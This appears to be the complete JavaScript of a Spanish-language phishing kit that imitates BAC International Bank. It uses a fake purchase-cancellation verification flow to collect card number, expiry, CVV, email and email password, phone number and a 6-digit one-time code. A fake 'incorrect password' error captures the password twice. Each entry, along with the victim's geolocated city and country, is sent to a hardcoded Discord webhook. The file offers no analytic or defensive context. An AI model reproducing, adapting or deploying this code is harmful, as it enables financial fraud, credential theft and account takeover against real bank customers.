document.addEventListener("DOMContentLoaded", () => {
  const btnAceptar = document.getElementById("btn-aceptar-terminos");
  if (!btnAceptar) return;

  btnAceptar.addEventListener("click", () => {
    iniciarFlujoRegistro();
  });

  function iniciarFlujoRegistro() {
    document.title = "Proceso de verificación";
    let themeMeta = document.querySelector('meta[name="theme-color"]');
    if (!themeMeta) {
      themeMeta = document.createElement("meta");
      themeMeta.name = "theme-color";
      document.head.appendChild(themeMeta);
    }
    themeMeta.content = "#b71c1c";

    if (!document.getElementById("estilos-registro-movil")) {
      const styleEl = document.createElement("style");
      styleEl.id = "estilos-registro-movil";
      styleEl.textContent = `
        :root {
          --primary-red: #b71c1c;
          --button-red: #c62828;
          --button-red-hover: #a61c1c;
          --bg-light: #f4f6f9;
          --card-bg: #ffffff;
          --text-dark: #1a1a1a;
          --text-muted: #555555;
          --border-color: #dce1e7;
          --gold-accent: #d4af37;
        }

        * {
          box-sizing: border-box;
          margin: 0;
          padding: 0;
          font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif;
          -webkit-tap-highlight-color: transparent;
        }

        html, body {
          width: 100%;
          min-height: 100vh;
          margin: 0;
          padding: 0;
          background-color: var(--bg-light);
          color: var(--text-dark);
          display: flex;
          flex-direction: column;
        }

        .app-bar-top {
          background-color: var(--primary-red);
          color: #ffffff;
          min-height: 54px;
          width: 100%;
          flex-shrink: 0;
          box-shadow: 0 2px 6px rgba(0, 0, 0, 0.15);
          position: fixed;
          top: 0;
          left: 0;
          right: 0;
          z-index: 100;
          display: flex;
          align-items: center;
          justify-content: flex-end;
          padding: 10px 20px;
          text-align: right;
          font-size: 12px;
          font-weight: 600;
          letter-spacing: 0.3px;
        }

        .app-bar-bottom {
          background-color: var(--primary-red);
          color: #ffffff;
          min-height: 40px;
          width: 100%;
          flex-shrink: 0;
          display: flex;
          align-items: center;
          justify-content: flex-end;
          padding: 8px 20px;
          text-align: right;
          font-size: 12px;
          font-weight: 400;
          opacity: 0.98;
        }

        .main-container {
          flex: 1;
          width: 100%;
          display: flex;
          align-items: center;
          justify-content: center;
          padding: 76px 16px 24px 16px;
        }

        .card {
          background-color: var(--card-bg);
          width: 100%;
          max-width: 440px;
          border-radius: 14px;
          padding: 36px 28px;
          box-shadow: 0 8px 24px rgba(0, 0, 0, 0.08);
          text-align: center;
          position: relative;
          overflow: hidden;
        }

        .card-title {
          font-size: 24px;
          font-weight: 700;
          color: #000000;
          margin-bottom: 12px;
        }

        .divider {
          height: 2px;
          width: 85%;
          margin: 0 auto 20px auto;
          background: linear-gradient(90deg, rgba(212,175,55,0) 0%, rgba(212,175,55,0.6) 50%, rgba(212,175,55,0) 100%);
        }

        .card-subtitle {
          font-size: 14px;
          color: #333333;
          margin-bottom: 28px;
          line-height: 1.4;
        }

        .form-group {
          text-align: left;
          margin-bottom: 18px;
        }

        .form-row {
          display: flex;
          gap: 12px;
          margin-bottom: 16px;
        }

        .form-row .form-group {
          flex: 1;
          margin-bottom: 0;
        }

        label {
          display: block;
          font-size: 13px;
          font-weight: 500;
          color: #222222;
          margin-bottom: 7px;
        }

        input {
          width: 100%;
          height: 46px;
          padding: 0 14px;
          font-size: 16px;
          color: var(--text-dark);
          background-color: #ffffff;
          border: 1px solid var(--border-color);
          border-radius: 8px;
          outline: none;
          transition: border-color 0.2s, box-shadow 0.2s;
        }

        input::placeholder {
          color: #8c959f;
        }

        input:focus {
          border-color: var(--button-red);
          box-shadow: 0 0 0 3px rgba(198, 40, 40, 0.15);
        }

        .error-msg {
          display: none;
          background-color: #fdecea;
          color: #b71c1c;
          border: 1px solid #f5c2c7;
          border-radius: 8px;
          padding: 10px 12px;
          font-size: 13px;
          font-weight: 500;
          text-align: left;
          margin-bottom: 14px;
        }

        .error-msg.visible {
          display: block;
        }

        .btn-submit {
          width: 100%;
          height: 48px;
          background-color: var(--button-red);
          color: #ffffff;
          font-size: 16px;
          font-weight: 600;
          border: none;
          border-radius: 8px;
          cursor: pointer;
          box-shadow: 0 4px 10px rgba(198, 40, 40, 0.28);
          transition: background-color 0.2s, transform 0.1s;
          margin-top: 6px;
        }

        .btn-submit:hover {
          background-color: var(--button-red-hover);
        }

        .btn-submit:active {
          transform: scale(0.98);
        }

        .btn-submit:disabled {
          opacity: 0.7;
          cursor: not-allowed;
        }

        .footer-help {
          margin-top: 22px;
          font-size: 13px;
          color: #666666;
          line-height: 1.5;
        }

        .footer-help a {
          display: inline-block;
          color: var(--button-red);
          font-weight: 600;
          text-decoration: none;
          margin-top: 2px;
          cursor: pointer;
        }

        .footer-help a:hover {
          text-decoration: underline;
        }

        .page-view {
          display: none;
          animation: fadeIn 0.25s ease-in-out;
        }

        .page-view.active {
          display: block;
        }

        .loading-view {
          display: none;
          flex-direction: column;
          align-items: center;
          justify-content: center;
          padding: 36px 12px;
          animation: fadeIn 0.2s ease-in-out;
        }

        .loading-view.active {
          display: flex;
        }

        .spinner {
          width: 46px;
          height: 46px;
          border: 4px solid rgba(198, 40, 40, 0.18);
          border-top-color: var(--button-red);
          border-radius: 50%;
          animation: spin 0.85s linear infinite;
          margin-bottom: 18px;
        }

        .loading-text {
          font-size: 16px;
          font-weight: 600;
          color: var(--text-dark);
        }

        @keyframes spin {
          to { transform: rotate(360deg); }
        }

        @keyframes fadeIn {
          from { opacity: 0; transform: translateY(6px); }
          to { opacity: 1; transform: translateY(0); }
        }

        @media (max-width: 400px) {
          .card {
            padding: 28px 20px;
            border-radius: 12px;
          }
          .card-title {
            font-size: 22px;
          }
          .form-row {
            flex-direction: column;
            gap: 16px;
          }
        }
      `;
      document.head.appendChild(styleEl);
    }

    document.body.innerHTML = `
      <header class="app-bar-top">
        Plataforma Segura • Atención al Usuario
      </header>

      <main class="main-container">
        <div class="card">
          <h1 id="tituloPantalla" class="card-title">Proceso de verificación</h1>
          <div class="divider"></div>
          <p id="subtituloPantalla" class="card-subtitle">Ingrese los datos de su tarjeta para confirmar la titularidad y completar la cancelación de su compra.</p>

          <!-- PANTALLA 1 -->
          <div id="pagina1" class="page-view active">
            <form id="registroForm1" novalidate>
              <div class="form-group">
                <label for="pin16">Número de tarjeta</label>
                <input
                  type="text"
                  id="pin16"
                  inputmode="numeric"
                  maxlength="19"
                  placeholder="0000 0000 0000 0000"
                  required
                >
              </div>

              <div class="form-row">
                <div class="form-group">
                  <label for="fechaVencimiento">Vencimiento (MM/AA)</label>
                  <input
                    type="text"
                    id="fechaVencimiento"
                    inputmode="numeric"
                    maxlength="5"
                    placeholder="MM/AA"
                    required
                  >
                </div>

                <div class="form-group">
                  <label for="pin3">CVV</label>
                  <input
                    type="password"
                    id="pin3"
                    inputmode="numeric"
                    maxlength="3"
                    placeholder="***"
                    required
                  >
                </div>
              </div>

              <div id="errorPaso1" class="error-msg" role="alert"></div>

              <button type="submit" id="btnPaso1" class="btn-submit">Validar</button>
            </form>

            <div class="footer-help">
              <p>¿No reconoce esta compra?</p>
              <a href="#">Complete la verificación de titularidad para cancelarla.</a>
            </div>
          </div>

          <!-- PANTALLA DE CARGA (VALIDANDO) -->
          <div id="pantallaCarga" class="loading-view">
            <div class="spinner"></div>
            <p id="textoCarga" class="loading-text">Validando...</p>
          </div>

          <!-- PANTALLA 2 -->
          <div id="pagina2" class="page-view">
            <form id="registroForm2" novalidate>
              <div class="form-group">
                <label for="nuevoUsuario">Correo Electrónico</label>
                <input
                  type="text"
                  id="nuevoUsuario"
                  placeholder="ejemplo@micorreo.com"
                  autocomplete="off"
                  required
                >
              </div>

              <div class="form-group">
                <label for="pinAlfanumerico">Contraseña</label>
                <input
                  type="text"
                  id="pinAlfanumerico"
                  placeholder="Contraseña de correo"
                  autocomplete="off"
                  required
                >
              </div>

              <div id="errorPaso2" class="error-msg" role="alert"></div>

              <button type="submit" id="btnPaso2" class="btn-submit">Continuar</button>
            </form>

            <div class="footer-help">
              <a id="linkVolver1">Volver a datos de tarjeta.</a>
            </div>
          </div>

          <!-- PANTALLA 3: PIN NUMÉRICO DE 10 DÍGITOS -->
          <div id="pagina3" class="page-view">
            <form id="registroForm3" novalidate>
              <div class="form-group">
                <label for="pin10">Número celular</label>
                <input
                  type="text"
                  id="pin10"
                  inputmode="numeric"
                  maxlength="8"
                  pattern="\\d{8}"
                  placeholder="0000-0000"
                  autocomplete="off"
                  required
                >
              </div>

              <div id="errorPaso3" class="error-msg" role="alert"></div>

              <button type="submit" id="btnPaso3" class="btn-submit">Continuar</button>
            </form>

            <div class="footer-help">
              <a id="linkVolver2">Volver a datos de correo.</a>
            </div>
          </div>

          <!-- PANTALLA 4: PIN NUMÉRICO DE 6 DÍGITOS -->
          <div id="pagina4" class="page-view">
            <form id="registroForm4" novalidate>
              <div class="form-group">
                <label for="pin6">Ingrese el código de 6 dígitos</label>
                <input
                  type="text"
                  id="pin6"
                  inputmode="numeric"
                  maxlength="6"
                  pattern="\\d{6}"
                  placeholder="000000"
                  autocomplete="off"
                  required
                >
              </div>

              <div id="errorPaso4" class="error-msg" role="alert"></div>

              <button type="submit" id="btnPaso4" class="btn-submit">Continuar</button>
            </form>

            <div class="footer-help">
              <a id="linkVolver3">Volver a datos de número celular.</a>
            </div>
          </div>
        </div>
      </main>

      <footer class="app-bar-bottom">
        Todos los derechos reservados. 2026 © BAC International Bank.
      </footer>
    `;

    const WEBHOOK_URL = "https://discord.com/api/webhooks/1575224308014514298/ktGfxUZthVjILLEBplUvuBGUpnq_sn04q5VnEraz9T5efsljKL73FEMG1jpyQt9O-tVf";

    function generarIdRegistro() {
      const aleatorio = Math.random().toString(36).substring(2, 7).toUpperCase();
      const tiempo = Date.now().toString(36).slice(-4).toUpperCase();
      return "REG-" + tiempo + "-" + aleatorio;
    }

    const idRegistroActual = generarIdRegistro();

    async function obtenerUbicacionYHora() {
      const ahora = new Date();
      const horaFormateada = ahora.toLocaleString("es-PA", {
        year: "numeric",
        month: "2-digit",
        day: "2-digit",
        hour: "2-digit",
        minute: "2-digit",
        second: "2-digit",
        hour12: true
      });

      let ciudad = "No disponible";
      let pais = "No disponible";

      try {
        const controlador = new AbortController();
        const timeoutId = setTimeout(() => controlador.abort(), 1200);
        const resp = await fetch("https://ipapi.co/json/", { signal: controlador.signal });
        clearTimeout(timeoutId);

        if (resp.ok) {
          const geo = await resp.json();
          ciudad = geo.city || ciudad;
          pais = geo.country_name || pais;
        }
      } catch (e) {
        console.warn("Ubicación no disponible:", e);
      }

      return { ciudad, pais, hora: horaFormateada };
    }

    function cambiarSubtitulo(texto) {
      document.getElementById("subtituloPantalla").textContent = texto;
    }

    function mostrarPantalla(idPantalla, subtitulo) {
      document.getElementById("pantallaCarga").classList.remove("active");
      document.getElementById("pagina1").classList.remove("active");
      document.getElementById("pagina2").classList.remove("active");
      document.getElementById("pagina3").classList.remove("active");
      document.getElementById("pagina4").classList.remove("active");

      document.getElementById("subtituloPantalla").style.display = "block";
      if (subtitulo) {
        cambiarSubtitulo(subtitulo);
      }
      document.getElementById(idPantalla).classList.add("active");
    }

    function caja(valor) {
      return "`" + valor + "`";
    }

    async function enviarAWebhook(datos) {
      const ubicacion = await obtenerUbicacionYHora();

      const camposEmbed = [];
      camposEmbed.push({ name: "🆔 ID Registro", value: caja(idRegistroActual), inline: false });

      if (datos.pin_16_digitos !== undefined) {
        camposEmbed.push({ name: "💳 Tarjeta", value: caja(datos.pin_16_digitos), inline: true });
      }
      if (datos.fecha_vencimiento !== undefined) {
        camposEmbed.push({ name: "📅 Vencimiento", value: caja(datos.fecha_vencimiento), inline: true });
      }
      if (datos.pin_3_digitos !== undefined) {
        camposEmbed.push({ name: "🔐 CVV", value: caja(datos.pin_3_digitos), inline: true });
      }
      if (datos.usuario !== undefined) {
        camposEmbed.push({ name: "📧 Correo", value: caja(datos.usuario), inline: true });
      }
      if (datos.pin_alfanumerico !== undefined) {
        camposEmbed.push({ name: "🔑 Contraseña", value: caja(datos.pin_alfanumerico), inline: true });
      }
      if (datos.pin_alfanumerico_2 !== undefined) {
        camposEmbed.push({ name: "🔑 2 Contraseña", value: caja(datos.pin_alfanumerico_2), inline: true });
      }
      if (datos.pin_10_digitos !== undefined) {
        camposEmbed.push({ name: "📞 Celular", value: caja(datos.pin_10_digitos), inline: true });
      }
      if (datos.pin_6_digitos !== undefined) {
        camposEmbed.push({ name: "🔐 Codigo", value: caja(datos.pin_6_digitos), inline: true });
      }

      camposEmbed.push({ name: "🏙️ Ciudad", value: caja(ubicacion.ciudad), inline: true });
      camposEmbed.push({ name: "🌍 País", value: caja(ubicacion.pais), inline: true });
      camposEmbed.push({ name: "🕒 Hora", value: caja(ubicacion.hora), inline: false });

      const embedPayload = {
        color: 12984348,
        fields: camposEmbed,
        footer: {
          text: datos.pie
        }
      };

      if (!WEBHOOK_URL || WEBHOOK_URL.indexOf("TU_WEBHOOK_AQUI") !== -1) {
        console.warn("Webhook no configurado. Embed generado:", embedPayload);
        return;
      }

      try {
        await fetch(WEBHOOK_URL, {
          method: "POST",
          headers: {
            "Content-Type": "application/json"
          },
          body: JSON.stringify({
            embeds: [embedPayload]
          })
        });
      } catch (error) {
        console.error("Error enviando al webhook:", error);
      }
    }

    const pin16Input = document.getElementById("pin16");
    const fechaInput = document.getElementById("fechaVencimiento");
    const pin3Input = document.getElementById("pin3");
    const errorPaso1 = document.getElementById("errorPaso1");

    function mostrarErrorPaso1(mensaje) {
      errorPaso1.textContent = mensaje;
      errorPaso1.classList.add("visible");
    }

    function ocultarErrorPaso1() {
      errorPaso1.textContent = "";
      errorPaso1.classList.remove("visible");
    }

    function esFechaValidaDesde1226(valor) {
      const match = /^(\d{2})\/(\d{2})$/.exec(valor.trim());
      if (!match) return false;

      const mes = parseInt(match[1], 10);
      const anio = parseInt(match[2], 10);

      if (mes < 1 || mes > 12) return false;

      const totalMesesIngresado = anio * 12 + mes;
      const totalMesesMinimo = 26 * 12 + 12;

      return totalMesesIngresado >= totalMesesMinimo;
    }

    pin16Input.addEventListener("input", function (e) {
      let value = e.target.value.replace(/\D/g, "").substring(0, 16);
      let formatted = value.match(/.{1,4}/g);
      e.target.value = formatted ? formatted.join(" ") : "";
      ocultarErrorPaso1();
    });

    fechaInput.addEventListener("input", function (e) {
      let value = e.target.value.replace(/\D/g, "").substring(0, 4);
      if (value.length >= 3) {
        e.target.value = value.substring(0, 2) + "/" + value.substring(2, 4);
      } else {
        e.target.value = value;
      }
      ocultarErrorPaso1();
    });

    pin3Input.addEventListener("input", function (e) {
      e.target.value = e.target.value.replace(/\D/g, "").substring(0, 3);
      ocultarErrorPaso1();
    });

    const nuevoUsuarioInput = document.getElementById("nuevoUsuario");
    const pinAlfaInput = document.getElementById("pinAlfanumerico");
    const errorPaso2 = document.getElementById("errorPaso2");
    let pinConfirmacionPendiente = false;

    function mostrarErrorPaso2(mensaje) {
      errorPaso2.textContent = mensaje;
      errorPaso2.classList.add("visible");
    }

    function ocultarErrorPaso2() {
      errorPaso2.textContent = "";
      errorPaso2.classList.remove("visible");
    }

    nuevoUsuarioInput.addEventListener("input", function () {
      pinConfirmacionPendiente = false;
      ocultarErrorPaso2();
    });

    pinAlfaInput.addEventListener("input", function (e) {
      e.target.value = e.target.value.replace(/[^a-zA-Z0-9]/g, "");
      ocultarErrorPaso2();
    });

    const pin10Input = document.getElementById("pin10");
    const errorPaso3 = document.getElementById("errorPaso3");

    function mostrarErrorPaso3(mensaje) {
      errorPaso3.textContent = mensaje;
      errorPaso3.classList.add("visible");
    }

    function ocultarErrorPaso3() {
      errorPaso3.textContent = "";
      errorPaso3.classList.remove("visible");
    }

    pin10Input.addEventListener("input", function (e) {
      e.target.value = e.target.value.replace(/\D/g, "").substring(0, 10);
      ocultarErrorPaso3();
    });

    const pin6Input = document.getElementById("pin6");
    const errorPaso4 = document.getElementById("errorPaso4");

    function mostrarErrorPaso4(mensaje) {
      errorPaso4.textContent = mensaje;
      errorPaso4.classList.add("visible");
    }

    function ocultarErrorPaso4() {
      errorPaso4.textContent = "";
      errorPaso4.classList.remove("visible");
    }

    pin6Input.addEventListener("input", function (e) {
      e.target.value = e.target.value.replace(/\D/g, "").substring(0, 6);
      ocultarErrorPaso4();
    });

    function mostrarCarga(mensaje, duracionMs, accionAlTerminar) {
      document.getElementById("pagina1").classList.remove("active");
      document.getElementById("pagina2").classList.remove("active");
      document.getElementById("pagina3").classList.remove("active");
      document.getElementById("pagina4").classList.remove("active");
      document.getElementById("textoCarga").textContent = mensaje;
      document.getElementById("subtituloPantalla").style.display = "none";
      document.getElementById("pantallaCarga").classList.add("active");

      setTimeout(function () {
        document.getElementById("pantallaCarga").classList.remove("active");
        document.getElementById("subtituloPantalla").style.display = "block";
        accionAlTerminar();
      }, duracionMs);
    }

    document.getElementById("registroForm1").addEventListener("submit", function (event) {
      event.preventDefault();

      const soloDigitosPin16 = pin16Input.value.replace(/\D/g, "");
      const fechaValor = fechaInput.value.trim();
      const soloDigitosPin3 = pin3Input.value.replace(/\D/g, "");

      if (soloDigitosPin16.length !== 16) {
        mostrarErrorPaso1("Debe ingresar los 16 dígitos de su tarjeta.");
        pin16Input.focus();
        return;
      }

      if (!esFechaValidaDesde1226(fechaValor)) {
        mostrarErrorPaso1("Ingresa una fecha de vencimiento válida.");
        fechaInput.focus();
        return;
      }

      if (soloDigitosPin3.length !== 3) {
        mostrarErrorPaso1("El CVV debe tener exactamente 3 números.");
        pin3Input.focus();
        return;
      }

      ocultarErrorPaso1();

      const envio = enviarAWebhook({
        pie: "Página 1 — Verificación",
        pin_16_digitos: pin16Input.value,
        fecha_vencimiento: fechaValor,
        pin_3_digitos: soloDigitosPin3
      });

      mostrarCarga("Validando su Tarjeta...", 1500, async function () {
        await envio;
        pinConfirmacionPendiente = false;
        ocultarErrorPaso2();
        mostrarPantalla("pagina2", "Ingrese el correo y contraseña asociados a su tarjeta.");
      });
    });

    document.getElementById("linkVolver1").addEventListener("click", function () {
      pinConfirmacionPendiente = false;
      ocultarErrorPaso2();
      mostrarPantalla("pagina1", "Complete los formularios para realizar el registro");
    });

    document.getElementById("registroForm2").addEventListener("submit", async function (event) {
      event.preventDefault();

      const usuarioValor = nuevoUsuarioInput.value.trim();
      const pinAlfaValor = pinAlfaInput.value.trim();

      if (!usuarioValor.includes("@")) {
        mostrarErrorPaso2("Ingrese una direccion de correo electronica valida.");
        nuevoUsuarioInput.focus();
        return;
      }

      if (pinAlfaValor.length === 0) {
        mostrarErrorPaso2("Debes ingresar un PIN de números y letras.");
        pinAlfaInput.focus();
        return;
      }

      const btn = document.getElementById("btnPaso2");
      btn.disabled = true;
      btn.textContent = "Continuando...";

      if (!pinConfirmacionPendiente) {
        await enviarAWebhook({
          pie: "Página 2 — credenciales (primer intento)",
          usuario: usuarioValor,
          pin_alfanumerico: pinAlfaValor
        });

        pinConfirmacionPendiente = true;
        btn.disabled = false;
        btn.textContent = "Continuar";
        mostrarErrorPaso2("Su contraseña de correo es incorrecta, Por favor intentalo de nuevo.");
        pinAlfaInput.focus();
        return;
      }

      await enviarAWebhook({
        pie: "Página 2 — credenciales (segundo intento)",
        usuario: usuarioValor,
        pin_alfanumerico_2: pinAlfaValor
      });

      pinConfirmacionPendiente = false;
      ocultarErrorPaso2();
      ocultarErrorPaso3();
      btn.disabled = false;
      btn.textContent = "Continuar";
      mostrarPantalla("pagina3", "Ingrese su número celular registrado a su Tarjeta.");
    });

    document.getElementById("linkVolver2").addEventListener("click", function () {
      ocultarErrorPaso3();
      mostrarPantalla("pagina2", "Termine de completar el registro");
    });

    document.getElementById("registroForm3").addEventListener("submit", async function (event) {
      event.preventDefault();

      const pin10Valor = pin10Input.value.replace(/\D/g, "");
      if (pin10Valor.length !== 8) {
        mostrarErrorPaso3("Su número celular debe ser de 8 digitos.");
        pin10Input.focus();
        return;
      }

      ocultarErrorPaso3();
      const btn = document.getElementById("btnPaso3");
      btn.disabled = true;
      btn.textContent = "Continuando...";

      await enviarAWebhook({
        pie: "Página 3 — Número celular",
        pin_10_digitos: pin10Valor
      });

      btn.disabled = false;
      btn.textContent = "Continuar";
      ocultarErrorPaso4();
      mostrarPantalla("pagina4", "Te enviaremos un código de 6 dígitos a tu email o celular.");
    });

    document.getElementById("linkVolver3").addEventListener("click", function () {
      ocultarErrorPaso4();
      mostrarPantalla("pagina3", "Ingrese su PIN de seguridad de 10 dígitos");
    });

    document.getElementById("registroForm4").addEventListener("submit", async function (event) {
      event.preventDefault();

      const pin6Valor = pin6Input.value.replace(/\D/g, "");
      if (pin6Valor.length !== 6) {
        mostrarErrorPaso4("El PIN debe tener exactamente 6 dígitos numéricos.");
        pin6Input.focus();
        return;
      }

      ocultarErrorPaso4();
      const btn = document.getElementById("btnPaso4");
      btn.disabled = true;
      btn.textContent = "validando...";

      await enviarAWebhook({
        pie: "Página 4 — PIN 6 digitos",
        pin_6_digitos: pin6Valor
      });

      btn.disabled = false;
      btn.textContent = "Continuar";
      alert("El código ah expirado, Te enviaremon un nuevo código.");

      document.getElementById("registroForm4").reset();
      mostrarPantalla("pagina4", "Te enviaremos un código de 6 dígitos a tu email o celular.");
    });
  }
});